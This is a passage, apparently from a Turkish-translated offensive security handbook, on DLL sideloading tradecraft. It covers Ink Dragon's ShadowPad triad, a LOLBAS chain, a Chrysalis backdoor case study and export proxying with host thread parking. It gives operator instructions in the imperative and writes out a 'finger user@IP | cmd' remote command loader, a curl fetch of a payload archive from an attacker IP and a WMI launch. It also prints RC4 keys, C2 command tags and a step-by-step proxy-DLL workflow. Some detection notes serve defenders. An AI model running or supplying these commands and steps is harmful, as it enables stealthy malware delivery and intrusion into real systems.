Check Point, Ink Dragon’ın temel payload’u diskte şifreli tutarken meşru yazılımlar arasına karışmak için **üç dosyalı bir üçlü** kullanarak ShadowPad’i nasıl dağıttığını açıkladı:<sup>[[12]](#references)</sup>

1. **İmzalı host EXE** – AMD, Realtek veya NVIDIA gibi üreticilerin dosyaları kötüye kullanılır (`vncutil64.exe`, `ApplicationLogs.exe`, `msedge_proxyLog.exe`). Saldırganlar, çalıştırılabilir dosyanın adını bir Windows binary’si gibi görünecek şekilde değiştirir (örneğin `conhost.exe`), ancak Authenticode imzası geçerliliğini korur.
2. **Kötü amaçlı loader DLL** – beklenen bir adla (`vncutil64loc.dll`, `atiadlxy.dll`, `msedge_proxyLogLOC.dll`) EXE’nin yanına yerleştirilir. DLL genellikle ScatterBrain framework’üyle obfuscate edilmiş bir MFC binary’sidir; tek görevi şifrelenmiş blob’u bulmak, şifresini çözmek ve ShadowPad’i reflective olarak map etmektir.
3. **Şifrelenmiş payload blob’u** – çoğunlukla aynı dizinde `<name>.tmp` olarak saklanır. Loader, şifresi çözülmüş payload’u belleğe map ettikten sonra adli inceleme kanıtlarını yok etmek için TMP dosyasını siler.

Operasyonel yöntemlere ilişkin notlar:

* İmzalı EXE’nin adını değiştirmek (PE başlığındaki özgün `OriginalFileName` değerini koruyarak), üretici imzasını muhafaza ederken bir Windows binary’si gibi görünmesini sağlar. Bu nedenle Ink Dragon’ın, gerçekte AMD/NVIDIA yardımcı programları olan `conhost.exe` görünümlü binary’ler yerleştirme alışkanlığını taklit edin.
* Çalıştırılabilir dosya güvenilir olarak kalacağı için, çoğu izin listesi kontrolü açısından kötü amaçlı DLL’inizin onun yanında bulunması yeterlidir. Loader DLL’i özelleştirmeye odaklanın; imzalı ana dosya genellikle değiştirilmeden çalıştırılabilir.
* ShadowPad’in decryptor’ı, TMP blob’unun loader’ın yanında bulunmasını ve map işleminden sonra dosyanın içeriğini sıfırlayabilmesi için yazılabilir olmasını bekler. Payload yüklenene kadar dizini yazılabilir tutun; belleğe yüklendikten sonra TMP dosyası OPSEC açısından güvenle silinebilir.

### <span class="translation-source-anchor" id="lolbas-stager--staged-archive-sideloading-chain-finger--tarcurl--wmi"></span>LOLBAS stager + aşamalı arşiv sideloading zinciri (finger → tar/curl → WMI)

Operatörler, diskteki tek özel artefaktın güvenilir EXE’nin yanındaki kötü amaçlı DLL olması için DLL sideloading’i LOLBAS ile birlikte kullanır:<sup>[[1]](#references)</sup>

- **Uzak komut yükleyici (Finger):** Gizli bir PowerShell işlemi `cmd.exe /c` başlatır, komutları bir Finger sunucusundan alır ve bunları `cmd` işlemine pipe eder:

  ```powershell
  powershell.exe Start-Process cmd -ArgumentList '/c finger Galo@91.193.19.108 | cmd' -WindowStyle Hidden
  ```
  - `finger user@host`, TCP/79 üzerinden metin çeker; `| cmd`, sunucu yanıtını çalıştırarak operatörlerin ikinci aşamayı sunucu tarafında değiştirmesine olanak tanır.

- **Yerleşik indirme ve arşivden çıkarma:** Zararsız görünen bir uzantıya sahip arşivi indirin, içeriğini çıkarın ve sideload hedefi ile DLL’yi rastgele bir `%LocalAppData%` klasörüne yerleştirin:

  ```powershell
  $base = "$Env:LocalAppData"; $dir = Join-Path $base (Get-Random); curl -s -L -o "$dir.pdf" 79.141.172.212/tcp; mkdir "$dir"; tar -xf "$dir.pdf" -C "$dir"; $exe = "$dir\intelbq.exe"
  ```
  - `curl -s -L` ilerleme bilgisini gizler ve yönlendirmeleri takip eder; `tar -xf`, Windows'un yerleşik tar aracını kullanır.

- **WMI/CIM ile başlatma:** EXE'yi WMI aracılığıyla başlatın; böylece aynı konumda bulunan DLL yüklenirken telemetride CIM tarafından oluşturulmuş bir işlem görünür:

  ```powershell
  Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = "`"$exe`""}
  ```
  - Yerel DLL'leri tercih eden ikili dosyalarla çalışır (ör. `intelbq.exe`, `nearby_share.exe`); payload (ör. Remcos) güvenilir ad altında çalışır.

- **Tespit:** `/p`, `/m` ve `/c` birlikte kullanıldığında `forfiles` için uyarı oluşturun; yönetici betikleri dışında nadiren görülür.


## <span class="translation-source-anchor" id="case-study-nsis-dropper--bitdefender-submission-wizard-sideload-chrysalis"></span>Vaka İncelemesi: NSIS dropper + Bitdefender Submission Wizard sideload (Chrysalis)

Yakın tarihli bir Lotus Blossom sızması, DLL sideload işlemi ve tamamen bellek içinde çalışan payload'ları hazırlayan NSIS ile paketlenmiş bir dropper sunmak için güvenilir bir güncelleme zincirini kötüye kullandı.<sup>[[13]](#references)</sup>

Saldırı akışı
- `update.exe` (NSIS), `%AppData%\Bluetooth` dizinini oluşturur, **HIDDEN** olarak işaretler, yeniden adlandırılmış bir Bitdefender Submission Wizard `BluetoothService.exe` dosyasını, kötü amaçlı bir `log.dll` dosyasını ve şifrelenmiş bir `BluetoothService` veri bloğunu bırakır; ardından EXE'yi başlatır.
- Ana EXE, `log.dll` dosyasını içe aktarır ve `LogInit`/`LogWrite` işlevlerini çağırır. `LogInit`, veri bloğunu mmap ile yükler; `LogWrite`, özel bir LCG tabanlı akışla (sabitler **0x19660D** / **0x3C6EF35F**, önceki bir hash'ten türetilmiş anahtar malzemesi) şifresini çözer, tamponun üzerine düz metin shellcode'u yazar, geçici bellek alanlarını serbest bırakır ve shellcode'a atlar.
- Bir IAT kullanmamak için yükleyici, dışa aktarılan adları **FNV-1a başlangıç değeri 0x811C9DC5 + asal sayı 0x1000193** kullanarak hash'ler; ardından Murmur tarzı bir karıştırma uygular (**0x85EBCA6B**) ve sonuçları salt eklenmiş hedef hash'lerle karşılaştırarak API'leri çözümler.

Ana shellcode (Chrysalis)
- PE benzeri ana modülün şifresini, `gQ2JR&9;` anahtarıyla toplama/XOR/çıkarma işlemlerini beş geçiş boyunca yineleyerek çözer; ardından içe aktarımları çözümlemeyi tamamlamak için dinamik olarak `Kernel32.dll` → `GetProcAddress` yükler.
- DLL adı dizgelerini çalışma zamanında karakter başına bit döndürme/XOR dönüşümleriyle yeniden oluşturur; ardından `oleaut32`, `advapi32`, `shlwapi`, `user32`, `wininet`, `ole32`, `shell32` yükler.
- **PEB → InMemoryOrderModuleList** üzerinde dolaşan, her dışa aktarma tablosunu Murmur tarzı karıştırmayla 4 baytlık bloklar hâlinde ayrıştıran ve yalnızca hash bulunamazsa `GetProcAddress` işlevine başvuran ikinci bir çözümleyici kullanır.

Gömülü yapılandırma ve C2
- Yapılandırma, bırakılan `BluetoothService` dosyasının **0x30808 ofsetinde** (**0x980** boyutunda) bulunur ve `qwhvb^435h&*7` anahtarıyla RC4 kullanılarak şifresi çözülür; böylece C2 URL'si ve User-Agent ortaya çıkar.
- Beacon'lar, bileşenleri noktayla ayrılmış bir ana makine profili oluşturur, başına `4Q` etiketini ekler, ardından HTTPS üzerinden `HttpSendRequestA` kullanmadan önce `vAuig34%^325hGV` anahtarıyla RC4 kullanarak şifreler. Yanıtların şifresi RC4 ile çözülür ve bir etiket seçimine göre işlenir (`4T` kabuk, `4V` süreç çalıştırma, `4W/4X` dosya yazma, `4Y` okuma/veri sızdırma, `4\\` kaldırma, `4` sürücü/dosya numaralandırma + parçalı aktarım durumları).
- Çalışma modu CLI argümanlarına bağlıdır: argüman yoksa `-i` seçeneğine işaret eden kalıcılık (servis/Run anahtarı) kurulur; `-i`, programı `-k` ile yeniden başlatır; `-k`, kurulumu atlar ve payload'ı çalıştırır.

Gözlemlenen alternatif yükleyici
- Aynı sızma sırasında Tiny C Compiler bırakıldı ve `C:\ProgramData\USOShared\` konumundan, yanında `libtcc.dll` bulunacak şekilde `svchost.exe -nostdlib -run conf.c` çalıştırıldı. Saldırganın sağladığı C kaynak kodu shellcode içeriyordu; bu kod derlendi ve diske bir PE yazılmadan bellek içinde çalıştırıldı. Şununla yeniden oluşturun:

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- Bu TCC tabanlı derleme ve çalıştırma aşaması, çalışma zamanında `Wininet.dll` dosyasını içe aktarıp kod içine sabitlenmiş bir URL’den ikinci aşama shellcode’u çekerek derleyici çalıştırması gibi görünen esnek bir loader sağladı.

## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>Export proxy’leme ve host thread’ini bekletme ile imzalı host üzerinden DLL sideloading

Bazı DLL sideloading zincirleri, kötü amaçlı DLL yüklendikten sonra meşru host’un çökmesi yerine sonraki aşamaları sorunsuzca yükleyebilecek kadar uzun süre çalışır durumda kalması için **kararlılık önlemleri** ekler.<sup>[[11]](#references)</sup>

Gözlemlenen örüntü
- Güvenilir bir EXE’yi, `version.dll` gibi beklenen bağımlılık adını kullanan kötü amaçlı bir DLL’nin yanına yerleştirin.
- Kötü amaçlı DLL, **beklenen her export’u proxy’leyerek** gerçek sistem DLL’sine (örneğin `%SystemRoot%\\System32\\version.dll`) yönlendirir; böylece import çözümlemesi başarılı olur ve host işlemi çalışmaya devam eder.
- Yüklendikten sonra kötü amaçlı DLL, ana thread’in işlemden çıkması veya işlemi sonlandıracak kod yollarını çalıştırması yerine sonsuz bir `Sleep` döngüsüne girmesi için **host’un entry point’ine yama uygular**.
- Yeni bir thread asıl kötü amaçlı işi gerçekleştirir: sonraki aşamadaki DLL’nin adını veya yolunu çözer (RC4/XOR yaygındır), ardından onu `LoadLibrary` ile başlatır.

Bu neden önemli
- Normal DLL proxy’leme API uyumluluğunu korur, ancak host’un sonraki aşamalar için yeterince uzun süre çalışır durumda kalacağını garanti etmez.
- Ana thread’i `Sleep(INFINITE)` içinde bekletmek, loader bir worker thread’de şifre çözme, aşama hazırlama veya ağ üzerinden başlatma işlemlerini gerçekleştirirken imzalı işlemi bellekte tutmanın basit bir yoludur.
- Yalnızca şüpheli bir `DllMain` aramak, dikkat çekici davranış host’un entry point’ine yama uygulandıktan ve ikincil bir thread başlatıldıktan sonra gerçekleşiyorsa bu örüntünün gözden kaçmasına neden olur.

Asgari iş akışı
1. İmzalı host EXE’yi kopyalayın ve yerel dizinden çözümlenen DLL’yi belirleyin.
2. Aynı fonksiyonları export eden ve bunları meşru DLL’ye yönlendiren bir proxy DLL oluşturun.
3. `DllMain(DLL_PROCESS_ATTACH)` içinde bir worker thread oluşturun.
4. Bu thread’den, host’un entry point’ine veya ana thread’in başlangıç yordamına `Sleep` üzerinde döngüye girecek şekilde yama uygulayın.
5. Sonraki aşamadaki DLL’nin adını/yapılandırmasını çözün ve `LoadLibrary` çağırın veya payload’u manual-map yöntemiyle yükleyin.

Savunma açısından incelenecek noktalar
- `version.dll` veya benzer şekilde yaygın kütüphaneleri `System32` yerine kendi uygulama dizinlerinden yükleyen imzalı işlemler.
- Özellikle `Sleep`/`SleepEx` yönüne çevrilen atlama/çağrı komutları olmak üzere, imaj yüklendikten kısa süre sonra işlem entry point’inde yapılan bellek yamaları.
- Proxy DLL tarafından oluşturulan ve adı şifresi çözülerek elde edilmiş ikinci bir DLL üzerinde hemen `LoadLibrary` çağıran thread’ler.
- `ProgramData`, `%TEMP%` veya arşivden çıkarılmış dosyaların bulunduğu yollar gibi yazılabilir hazırlık dizinlerinde, üreticiye ait yürütülebilir dosyaların yanına yerleştirilen ve tüm export’ları proxy’leyen DLL’ler.

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Red Canary – Tehdit İstihbaratı Bulguları: Ocak 2026](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729 - TPQMAssistant.exe Kullanılarak Yetki Yükseltme](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [Microsoft Store - TPQM Assistant UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna – TCAPT: DLL Hijacking](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc – Windows’ta DLL hijacking. Basit bir C örneği.](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Check Point Research – Nimbus Manticore, Avrupa’yı Hedef Alan Yeni Kötü Amaçlı Yazılım Dağıtıyor](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec – Hack-cessibility: DLL Hijacking ile Windows Yardımcıları Buluştuğunda](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [PoC – api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [Sysinternals Process Monitor](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 – Dijital İkizler: Gh0st RAT Dağıtan ve Giderek Değişen Kimliğe Bürünme Kampanyalarının Anatomisi](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 – Kesişen Çıkarlar: Bir Güneydoğu Asya Hükümetini Hedef Alan Tehdit Kümelerinin Analizi](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [Check Point Research – Ink Dragon’un İç Yüzü: Gizli Bir Saldırı Operasyonunun Aktarma Ağını ve İşleyişini Ortaya Çıkarmak](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [Rapid7 – Chrysalis Backdoor: Lotus Blossom’ın araç setine derinlemesine bakış](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – HTB Bruno ZipSlip → DLL hijacking zinciri](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [Unit 42 – İranlı APT Screening Serpens’in 2026 Casusluk Kampanyalarının İzlenmesi](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [Microsoft Learn – `<appDomainManagerAssembly>` öğesi](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [Microsoft Learn – `<appDomainManagerType>` öğesi](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [Microsoft Learn – `<probing>` öğesi](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [Microsoft Learn – `<bypassTrustedAppStrongNames>` öğesi](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [Microsoft Learn – `<publisherPolicy>` öğesi](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [Microsoft Learn – `<requiredRuntime>` öğesi](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [Check Point Research – Hızlı ve Öfkeli: İran Çatışması Sırasında Nimbus Manticore Operasyonları](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [Microsoft Learn – Görev Eylemleri](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 AppDomainManager](https://attack.mitre.org/techniques/T1574/014/)
- [25] [Unit 42 – CL-STA-1062, Güneydoğu Asya Hükümetlerini ve Kritik Altyapıyı Hedef Alıyor](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [Elastic Security Labs – Windows DLL Arama Sırası Hijacking Tekniğinin Elastic Defend 9.5.0 ile Yeniden Oluşturulması ve Tespit Edilmesi](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
- [27] [Microsoft Learn – Native AOT ile yerel kütüphaneler oluşturma](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
- [28] [Microsoft Learn – Native AOT ile yerel export’lar](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
- [29] [Microsoft Learn – ModuleInitializerAttribute](https://learn.microsoft.com/en-us/dotnet/api/system.runtime.compilerservices.moduleinitializerattribute?view=net-7.0)
- [30] [Microsoft Learn – Dinamik bağlantı kütüphanesi arama sırası](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [31] [Microsoft Learn – PE biçimi](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
- [32] [FortiGuard Labs – Meşru Yazılıma Gömülü Bir SectopRAT Varyantını Ortaya Çıkarmak](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [33] [Mandiant – LIGHTSHOW’u Çalmak (Birinci Bölüm)](https://cloud.google.com/blog/topics/threat-intelligence/lightshow-north-korea-unc2970/)
- [34] [Kaspersky Securelist – Operation FlashHole](https://securelist.com/lazarus-operation-flashhole/121541/)
- [35] [Kaspersky Securelist – NetamLoader XAML tabanlı .NET yükleme çatısı](https://securelist.com/netamloader/121676)
- [36] [ESET Research – SlippyNunchucks, Sogou Input Method’ın marka tanıtım mekanizmasını ele geçiriyor](https://welivesecurity.com/en/eset-research/slippynunchucks-hijacks-sogou-input-methods-brand-promotion-mechanism-to-distribute-malware)
